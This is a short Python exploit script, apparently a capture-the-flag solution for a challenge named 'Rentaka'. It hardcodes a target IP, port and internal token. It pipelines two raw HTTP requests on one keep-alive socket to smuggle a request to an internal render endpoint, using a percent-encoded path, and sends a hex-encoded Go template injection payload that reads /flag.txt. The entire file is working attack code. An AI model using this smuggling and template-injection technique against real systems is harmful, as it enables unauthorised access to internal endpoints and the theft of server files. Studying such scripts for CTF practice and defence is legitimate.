#!/usr/bin/env python3
"""Rentaka (GEMASTIK XIX 2026): request smuggling to reach the internal
render endpoint and trigger Go SSTI against /flag.txt.

The frontend normalizes Content-Length only, so two pipelined requests on a
single keep-alive connection are parsed differently by proxy and backend.
"""

import socket

HOST = "15.232.64.175"
PORT = 13401
TOKEN = "cc19541fba64e6e472cf32930f894815"

# hex("{{ReadFile \"/flag.txt\"}}")
TMPL = "7b7b5265616446696c6520222f666c61672e747874227d7d"


def main() -> None:
    raw = (
        f"GET /%69nternal/render?tmpl={TMPL} HTTP/1.1\r\n"
        f"Host: {HOST}:{PORT}\r\n"
        f"X-Internal-Token: {TOKEN}\r\n"
        "Content-Length: 0\r\n"
        "Connection: keep-alive\r\n"
        "\r\n"
        f"GET /internal/render?tmpl={TMPL} HTTP/1.1\r\n"
        f"Host: {HOST}:{PORT}\r\n"
        f"X-Internal-Token: {TOKEN}\r\n"
        "Connection: close\r\n"
        "\r\n"
    )

    with socket.create_connection((HOST, PORT), timeout=10) as s:
        s.settimeout(10)
        s.sendall(raw.encode())
        response = bytearray()
        while True:
            try:
                chunk = s.recv(8192)
            except socket.timeout:
                print("timeout")
                break
            if not chunk:
                break
            response.extend(chunk)

    print("Received", len(response), "bytes")
    print(response.decode(errors="replace"))


if __name__ == "__main__":
    main()
